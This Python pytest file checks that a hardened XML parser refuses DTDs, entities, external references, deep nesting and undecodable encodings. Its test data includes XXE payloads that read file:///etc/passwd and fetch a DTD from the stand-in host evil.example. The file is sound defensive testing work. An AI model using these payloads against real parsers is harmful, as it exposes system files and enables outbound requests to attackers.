"""The hardened XML parser refuses every DOCTYPE, entity and external reference; it is tested
now for a future admitted format and unreachable from a plan today (AC6, G3-SEC-08)."""

from __future__ import annotations

import pytest

from engine.parser_sandbox import FormatRefused, XmlRefused, admit_format, hardened_xml


@pytest.mark.threat("G3-SEC-08")
@pytest.mark.parametrize(
    ("body", "code"),
    [
        pytest.param(b'<!DOCTYPE a [<!ENTITY lol "lol">]><a>&lol;</a>', "doctype_refused",
                     id="internal-entity"),
        pytest.param(b'<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>',
                     "doctype_refused", id="external-entity"),
        pytest.param(b'<!DOCTYPE a SYSTEM "https://evil.example/a.dtd"><a/>', "doctype_refused",
                     id="external-dtd"),
        pytest.param(b'<?xml version="1.0"?><!DOCTYPE a [<!ENTITY % p SYSTEM "http://x/">%p;]>'
                     b"<a/>", "doctype_refused", id="parameter-entity"),
        pytest.param(b"<!DOCTYPE a><a/>", "doctype_refused", id="bare-doctype"),
        pytest.param(b"<a>&undeclared;</a>", "malformed_xml", id="undeclared-entity"),
        pytest.param(b"<a><b></a>", "malformed_xml", id="malformed"),
        pytest.param(b"<a/><b/>", "malformed_xml", id="two-roots"),
        pytest.param(b"<a>" * 33 + b"</a>" * 33, "depth_exceeded", id="deep"),
    ],
)  # fmt: skip
def test_doctype_entities_and_external_references_are_refused(body: bytes, code: str) -> None:
    """No DTD, entity declaration, external entity or parameter entity is ever processed."""
    with pytest.raises(XmlRefused) as refused:
        hardened_xml(body, max_bytes=4096)
    assert refused.value.code == code


def test_plain_xml_parses_into_an_immutable_tree() -> None:
    """Positive control: plain XML with the predefined entities and character references."""
    root = hardened_xml(b'<ward id="007"><name>A &amp; B &#67;</name></ward>', max_bytes=4096)
    assert (root.tag, root.attributes) == ("ward", (("id", "007"),))
    assert root.children[0].text == "A & B C"


def test_the_body_bound_is_enforced() -> None:
    """A body over ``max_bytes`` is refused before parsing."""
    with pytest.raises(XmlRefused) as refused:
        hardened_xml(b"<a/>", max_bytes=3)
    assert refused.value.code == "body_too_large"


def test_no_plan_routes_xml_to_the_parser() -> None:
    """XML is not an admitted format: admission refuses it as a plan format and as content."""
    with pytest.raises(FormatRefused):
        admit_format({"xml"}, "application/xml", b"<a/>")
    with pytest.raises(FormatRefused):
        admit_format({"json"}, "application/json", b"<a/>")


@pytest.mark.threat("G3-SEC-08")
@pytest.mark.parametrize(
    "body",
    [
        pytest.param(b'<?xml version="1.0" encoding="x-no-such-codec"?><a/>', id="unknown"),
        pytest.param(b'<?xml version="1.0" encoding="utf-7"?><a>+AGEAYgBj-</a>', id="utf-7"),
    ],
)
def test_an_encoding_expat_cannot_decode_is_a_refusal_not_a_raw_error(body: bytes) -> None:
    """An unknown or undecodable declared encoding is ``XmlRefused``, never a ``LookupError``
    escaping the outcome type."""
    with pytest.raises(XmlRefused):
        hardened_xml(body, max_bytes=1024)
